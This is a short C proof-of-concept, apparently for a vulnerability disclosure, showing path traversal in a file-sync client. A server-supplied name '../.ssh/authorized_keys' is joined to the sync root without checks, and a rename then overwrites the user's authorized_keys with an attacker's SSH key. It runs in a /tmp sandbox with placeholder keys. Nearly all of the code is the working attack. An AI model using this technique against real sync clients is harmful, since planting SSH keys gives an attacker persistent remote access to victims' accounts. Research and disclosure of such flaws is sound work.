#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <limits.h>

static void pathAppend(char *out, const char *base, const char *name) {
  if (base[0] == 0) { strcpy(out, name); return; }
  sprintf(out, "%s/%s", base, name);
}
static void put(const char *p, const char *s) { int f=open(p,O_CREAT|O_WRONLY|O_TRUNC,0644); write(f,s,strlen(s)); close(f); }
static void show(const char *p) {
  char b[96]={0}; int f=open(p,O_RDONLY);
  if(f<0){ printf("  %-46s <absent>\n", p); return; }
  int n=read(f,b,sizeof(b)-1); close(f);
  if(n>0 && b[n-1]=='\n') b[n-1]=0;
  printf("  %-46s [%s]\n", p, b);
}

int main(void) {
  // layout matches a real client: <home>/<syncroot>/...  so ../../ from inside syncroot reaches <home>
  system("rm -rf /tmp/mk4 && mkdir -p /tmp/mk4/user/Nextcloud /tmp/mk4/user/.ssh");
  put("/tmp/mk4/user/.ssh/authorized_keys", "ssh-ed25519 AAAA...victims-real-key");
  put("/tmp/mk4/user/Nextcloud/evil", "ssh-ed25519 AAAA...ATTACKER-KEY");

  char target[512], full[512];
  pathAppend(target, "", "../.ssh/authorized_keys");   // one level up from the sync root
  printf("server-supplied name  = ../.ssh/authorized_keys\n");
  printf("_target               = %s\n", target);
  pathAppend(full, "/tmp/mk4/user/Nextcloud", target);
  printf("fullLocalPath(_target)= %s\n\n", full);

  printf("BEFORE\n"); show("/tmp/mk4/user/.ssh/authorized_keys");
  int r = rename("/tmp/mk4/user/Nextcloud/evil", full);
  printf("rename rc=%d\n\nAFTER\n", r);
  show("/tmp/mk4/user/.ssh/authorized_keys");
  return 0;
}